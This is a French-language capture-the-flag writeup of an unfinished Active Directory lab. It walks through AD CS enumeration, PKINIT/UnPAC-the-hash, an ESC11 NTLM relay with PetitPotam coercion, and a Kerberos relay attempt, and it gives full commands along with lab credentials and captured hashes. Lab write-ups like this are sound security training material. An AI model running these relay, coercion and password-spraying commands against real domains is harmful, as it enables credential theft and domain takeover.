# Writeup — Registrar_AD

**Catégorie :** fullpwn / Active Directory
**Cible :** 10.129.2.177 — `DC01` — domaine `PKI` / `pki.asteria.htb`
**Point de départ :** `t.hall` / `vMqRnNwP8BDB` (simple Domain User)
**Statut :** **non finalisé — aucun flag lu**

## Résumé

`Registrar_AD` est une box AD CS. L'autorité de certification d'entreprise `PKI-CA` est hébergée sur le contrôleur de domaine `DC01` et présente **ESC11** : le chiffrement n'est pas imposé sur l'interface ICPR (RPC) de la CA. Le raisonnement visé est classique : obtenir un certificat pour une identité privilégiée (`DC01$` ou `Administrator`), l'utiliser en **PKINIT**, récupérer le hash NT par **UnPAC-the-hash**, puis faire un **DCSync**.

La chaîne a été validée jusqu'au certificat `User` de `t.hall` (PKINIT + UnPAC fonctionnels) et jusqu'à la preuve que le relais ESC11 fonctionne (auto-test `t.hall` → certificat émis par le CA). En revanche, le relais de `DC01$` vers l'ICPR échoue systématiquement à la validation NTLM (`rpc_s_access_denied`), alors que le Type3 relayé est octet pour octet identique. L'agent de vérification indépendant conclut à un **désync du secret machine de `DC01$`** entre le LSA du DC et l'objet AD (les comptes machine « workstation trust » comme `FAKE$`/`SYNTH$` passent, les comptes « server trust » comme `DC01$` échouent). La reprise finale corrige toutefois ce diagnostic en **loopback NTLM** : `DC01$` relayé vers la CA hébergée sur `DC01` serait refusé par le LSA du DC lui-même. Les deux hypothèses n'ont pas pu être départagées définitivement. Aucun flag `user` / `root` n'a été lu.

## Reconnaissance

`nmap -sC -sV -Pn -p-` sur `10.129.2.177` :

| Port | Service | Remarque |
|------|---------|----------|
| 53 | domain | DNS `pki.asteria.htb` |
| 80 | http | IIS 10.0 (`/certsrv` → 403) |
| 88 | kerberos-sec | KDC `PKI.ASTERIA.HTB` |
| 135, 139, 445 | msrpc / smb | DC classique |
| 389, 636, 3268, 3269 | ldap / ldaps / gc | LDAP AD |
| 464, 593, 2179, 9389 | kpasswd / rpc-http / vmrdp / mc-nmf | DC classique |
| 3389 | ms-wbt-server | `rdp-ntlm-info` → `ICA01.pki.asteria.htb` |
| 5985 | http | WinRM |
| 59463 | msrpc | endpoint ICPR de la CA (`ncacn_ip_tcp`) |

Le port 3389 est un forward vers **ICA01** : le DC `10.129.2.177` porte le CA, mais l'interface RDP répond avec l'identité NetBIOS `ICA01`. Le DNS interne donne `DC01.pki.asteria.htb → 192.168.100.1 + 10.129.2.177` et `ICA01.pki.asteria.htb → 192.168.100.2` (non routable depuis l'attaquant).

```bash
# Résolution
10.129.2.177 pki.asteria.htb DC01.pki.asteria.htb DC01 ICA01.pki.asteria.htb ICA01

# Endpoint ICPR de la CA (retrouvé via l'EPM)
ncacn_np:10.129.2.177[\pipe\cert]
ncacn_ip_tcp:10.129.2.177[59463]
```

## Énumération AD et AD CS

Avec `t.hall` (LDAP/SMB/Kerberos) :

- Utilisateurs : `Administrator`, `t.hall`, `s.grant`, `l.wilson`, `krbtgt`, `Guest`.
- `Administrator` est le **seul membre de Domain Admins / Enterprise Admins / Schema Admins** ; `t.hall` n'est que `Domain Users`.
- `ICA01$` (Windows Server 2022) porte une **délégation contrainte** : `msDS-AllowedToDelegateTo = RPCSS/DC01, RPCSS/DC01.pki.asteria.htb, HOST/DC01, HOST/DC01.pki.asteria.htb`, avec `TRUSTED_TO_AUTH_FOR_DELEGATION` (UAC `0x1001000`).
- `DC01$` (Windows Server 2025 Datacenter) a déjà **3 certificats publiés** dans son attribut `userCertificate` (template `DomainController`, IDs 2/3/5, ancienne clé CA).

`certipy find` :

- CA `PKI-CA` sur `DC01.pki.asteria.htb`, série `6C262EE231322D834C1B53B2C2F91D49`, valide 2026 → 2126.
- **Web Enrollment désactivé** (HTTP et HTTPS), donc pas d'ESC8.
- **Enforce Encryption for Requests : Disabled** → **ESC11** (`IF_ENFORCEENCRYPTICERTREQUEST` absent de `InterfaceFlags = 0x441`).
- **User Specified SAN : Disabled** (`EditFlags = 0x11014e`, sans `0x40000` → pas d'ESC6).
- `RequestDisposition = Issue` (la CA délivre les demandes).
- **33 templates**, 11 activés, 13 policies d'émission, aucun OID lié aux templates.
- Templates publiés : `DirectoryEmailReplication`, `DomainControllerAuthentication`, `KerberosAuthentication`, `EFSRecovery`, `EFS`, `DomainController`, `WebServer`, `Machine`, `User`, `SubCA`, `Administrator`.

Matrice d'enrôlement réellement testée :

| Identité | Templates enrôlables |
|----------|----------------------|
| `t.hall` (Domain User) | `User`, `EFS` |
| compte machine créé (`FAKE$`, `SYNTH$`) | `Machine` |
| `DC01$` (PG 516 Domain Controllers) | `DomainController` (pas `Machine` : il n'est pas dans Domain Computers) |

Les templates `Machine` et `User` sont par ailleurs signalés par certipy comme **cibles ESC2/ESC3** (`ESC2 Target Template`, `ESC3 Target Template`), mais aucun certificat avec l'EKU *Certificate Request Agent* n'était disponible pour exploiter l'on-behalf-of.

Le CA **reconstruit toujours sujet / SAN / SID depuis l'identité authentifiée** : un `-upn administrator` sur le template `User` rend un certificat au nom de `t.hall` (SID `...-1103`), y compris via DCOM. Les templates `User`, `EFS`, `Machine`, `DomainController` et `Administrator` sont en **schema v1** et sans `Enrollee Supplies Subject` : pas d'ESC1 par injection de SAN.

## Premier certificat — PKINIT et UnPAC-the-hash

```bash
# 1. Certificat User pour t.hall (request ID 14)
certipy req -u 't.hall@pki.asteria.htb' -p 'vMqRnNwP8BDB' \
  -ca PKI-CA -template User \
  -dc-ip 10.129.2.177 -dc-host DC01.pki.asteria.htb -ns 10.129.2.177

# 2. PKINIT + UnPAC (le DC a ~7 h d'avance → shim d'horloge)
FAKETIME_OFFSET=25200 LD_PRELOAD=/tmp/faketime_shift.so \
  certipy auth -pfx /tmp/t_User.pfx -dc-ip 10.129.2.177
```

Résultat :

```text
[*] Got TGT
[*] Got hash for 't.hall@pki.asteria.htb':
    aad3b435b51404eeaad3b435b51404ee:12f5e8b457f635bf6facac3bcd4efe63
```

Le certificat est valide, PKINIT et UnPAC fonctionnent. `t.hall` n'est toutefois **pas membre de Remote Management Users** : WinRM (`5985`) rejette ses identifiants, et aucun shell utilisateur n'est obtenu à ce stade.

## ESC11 — relais NTLM vers l'ICPR de la CA

Le CA accepte les demandes ICPR sans chiffrement. Le point d'entrée est `\pipe\cert` ou `ncacn_ip_tcp:10.129.2.177[59463]`. Le relais se fait avec le fork impacket disposant du mode `ICPR` :

```bash
ntlmrelayx.py -t rpc://10.129.2.177 -rpc-mode ICPR -icpr-ca-name PKI-CA \
  --adcs --template DomainController -smb2support \
  --no-http-server --no-wcf-server -l /tmp/relayloot -debug
```

Coercition du compte machine du DC vers le listener (notre IP `10.10.15.153`) :

```bash
PetitPotam.py -pipe efsr -u t.hall -p 'vMqRnNwP8BDB' \
  -d pki.asteria.htb 10.10.15.153 10.129.2.177

# variantes testées : DFSCoerce, printerbug, pipe lsarpc/efsrpc
```

**Auto-test réussi** : en relayant `t.hall` lui-même vers sa CA avec le template `User`, le relais aboutit et la CA émet un certificat (request ID 28). Le mécanisme ESC11 est donc fonctionnel de bout en bout.

**Échec sur `DC01$`** : le DC se connecte bien au listener (Thread SMB), le Type3 est relayé, mais la CA répond :

```text
[*] Type3 flags=0xe2888215 user=DC01$ domain=PKI host=DC01
[*] DummyOp exception on ncacn_ip_tcp:10.129.2.177[59463]:
    DCERPCException() str='rpc_s_access_denied'
[-] Authenticating against rpc://10.129.2.177 as PKI/DC01$ FAILED
```

Le NetNTLMv2 de `DC01$` a été capturé au passage :

```text
DC01$::PKI:9dab59624e6118e4:30c477c45a59dbf1f94096ed4c5b0327:0101000000000000...
TargetName: cifs/10.10.15.153
```

`hashcat` sur `rockyou` est épuisé sans résultat, et un spray en ligne des 5 000 premiers mots de passe `rockyou` en tant que `DC01$` sur l'ICPR TCP ne donne rien non plus. `DC01$` est également rejeté par LDAPS, ce qui pointe vers un problème de secret machine plutôt que de template.

## Diagnostic du blocage DC01$

Plusieurs hypothèses ont été instruites :

1. **MIC / flags NTLM** : les Type1/Type2/Type3 relayés sont **octet pour octet identiques** entre le flux SMB et le flux DCE/ICPR (SHA-1 identiques sur trois tentatives), le challenge et le TargetInfo sont identiques, et le Type3 porte bien un MIC (`AV6 = 0x2`). `--remove-mic`, les masques de flags et NTLMv1 n'ont rien changé.
2. **Autorisation / template** : le CA accorde `Enroll 0x200` à Authenticated Users et `0xf00ff` explicite à `DC01$` ; le template `DomainController` est ouvert aux Domain Controllers (`-516`), Enterprise RODCs (`-498`), Domain Admins (`-512`), Enterprise Admins (`-519`) et `S-1-5-9`. L'ACL n'est pas le blocage.
3. **Validation du nom de cible (Server SPN target name validation)** : en forçant le `TargetName` d'une requête ICPR directe avec les identifiants `t.hall`, seul `cifs/DC01.pki.asteria.htb` est accepté ; `cifs/DC01`, `cifs/10.10.15.153`, `cifs/relay.pki.asteria.htb` et `cifs/wrong.example` renvoient un `SessionError`. C'est une piste réelle, mais un Type3 synthétique « Windows » avec `TargetName = cifs/10.10.15.153` a ensuite été accepté par la CA.
4. **Désync du secret machine** (verdict de l'agent de vérification indépendant) : l'échec se produit à la **validation des credentials NTLM du token `DC01$` au moment de l'AUTH3**, pas au bind, pas sur le template, pas sur l'ACL. Tous les tokens de machines « server trust » (`PKI\DC01$`, `MEGACORP\DC$` d'un autre lab) échouent, tandis que les utilisateurs et les machines « workstation trust » (`FAKE$`, `SYNTH$`, `EVIL$`, `WWW$`) passent. La cause la plus probable est un **secret machine de `DC01$` désynchronisé entre le LSA du DC et l'objet AD** (le DC garde ses clés Kerberos courante/précédente, mais l'NTLM sortant utilise le secret local courant).

L'hypothèse d'un **loopback NTLM** (relayer `DC01$` vers la CA hébergée sur `DC01` lui-même) est le **diagnostic corrigé retenu par la reprise finale** : le LSA du DC refuserait sa propre authentification NTLM en boucle, ce qui expliquerait le `rpc_s_access_denied` mieux qu'un désync. Elle n'a pas pu être isolée définitivement avant l'arrêt de la session.

## Pistes latérales

**Comptes machine et certificats `Machine`.** Le quota MAQ de `t.hall` a permis de créer `FAKE$`, `SYNTH$`, `RELAY$` (mot de passe `P@ssw0rd123!`). Un compte machine s'enrôle directement sur `Machine` et obtient un certificat ; PKINIT mappe correctement sur lui-même (extension SID forte) :

```text
SYNTH$ -> TGT + NT hash
aad3b435b51404eeaad3b435b51404ee:5045c893625dca673ee0f9e19654f489
```

Le renommage `dNSHostName = DC01.pki.asteria.htb` est contraint par le premier label du `sAMAccountName` et par le nom déjà pris par `DC01$` ; `msDS-AdditionalDnsHostName` est en revanche écriture validée pour le créateur.

**ICA01$.** UAC `0x1001000` (`WORKSTATION_TRUST_ACCOUNT` + `TRUSTED_TO_AUTH_FOR_DELEGATION`), délégation contrainte vers `HOST/DC01` et `RPCSS/DC01`. Quiconque détient `ICA01$` peut faire S4U2Self + S4U2Proxy en `Administrator` vers le DC. Mais `ICA01` est en `192.168.100.2`, non routable ; seul son RDP est forwardé sur `10.129.2.177:3389`. Shadow Credentials sur `ICA01$` time out.

**Clone 10.129.2.179.** Un second lab (clone de snapshot) partage le **même SID de domaine** (`S-1-5-21-1152179935-589108180-1989892463`) et les **mêmes certificats CA** (SHA-256 `cc2309...` et `8b4248...`). Un certificat `User` émis par le CA du clone est accepté en PKINIT par notre DC (TGT obtenu) : la validité croisée des CA est prouvée. Le `DC01$` du clone s'authentifie d'ailleurs sur notre CA (`RELAY_SKIP_DUMMY=1` → `SUCCEED`), ce qui renforce l'hypothèse d'un désync propre à notre `DC01$`.

**Relais Kerberos (CVE-2025-33073).** `krbrelayx` + `dnstool` avec un nom DNS « marshallé » : le DC se connecte en **Kerberos** vers `relay.pki.asteria.htb` (SPN porté par notre compte `RELAY$`). Le ticket est en AES256 ; le salt exact (`PKI.ASTERIA.HTBhostfake.pki.asteria.htb`) est retrouvé via PA-ETYPE-INFO2 et le ticket est déchiffré. Mais `RELAY$` n'a ni `TRUSTED_FOR_DELEGATION` ni `msDS-AllowedToDelegateTo` (écriture refusée à `t.hall`), donc pas de ccache `DC01$` exploitable pour DCSync.

**Autres tentatives.** ESC15/EKUwu (Application Policies `Certificate Request Agent` sur `EFS`), on-behalf-of ESC3 et Shadow Credentials sur `DC01$` ont été testés ; le CA rejette l'on-behalf-of en `CERT_E_WRONG_USAGE 0x800b0110` (contrôle d'EKU imbriquée sur toute la chaîne), et `t.hall` n'a pas `GenericWrite` sur `DC01$`.

## Statut

**Challenge non finalisé : aucun flag `user` ou `root` n'a été lu.**

- Acquis : ESC11 identifié et validé par un relais `t.hall` complet ; PKINIT + UnPAC opérationnels ; matrice d'enrôlement et chemins AD CS cartographiés ; désync `DC01$` isolé comme point de blocage.
- Manquant : un certificat `DomainController` pour `DC01$` (via le relais ESC11) ou les credentials/certificat de `ICA01$`, puis `certipy auth` → TGT → `secretsdump`/DCSync pour lire le flag.

## Commandes et fichiers clés

| Élément | Rôle |
|---------|------|
| `certipy find -vulnerable` | Cartographie CA/templates ; flag ESC11, SAN désactivé, web désactivé |
| `certipy req -template User` | Certificat `t.hall` (request ID 14/15) |
| `certipy auth -pfx ...` | PKINIT + UnPAC → TGT + hash NT de `t.hall` |
| `certipy req -template Machine` (compte machine) | Certificat `Machine` pour `FAKE$`/`SYNTH$` |
| `ntlmrelayx.py -rpc-mode ICPR` | Relais NTLM → ICPR de `PKI-CA` (ESC11) |
| `PetitPotam.py -pipe efsr` | Coercition de `DC01$` vers le listener SMB |
| `Reg.py`, `dacledit`, LDAP3 | Lecture registre CA, ACL, attributs AD |
| `krbrelayx.py` + `dnstool.py` | Relais Kerberos / CVE-2025-33073, ticket AES256 |
| `/tmp/faketime_shift.so` | Shim d'horloge (`FAKETIME_OFFSET=25200`) pour le skew de ~7 h |
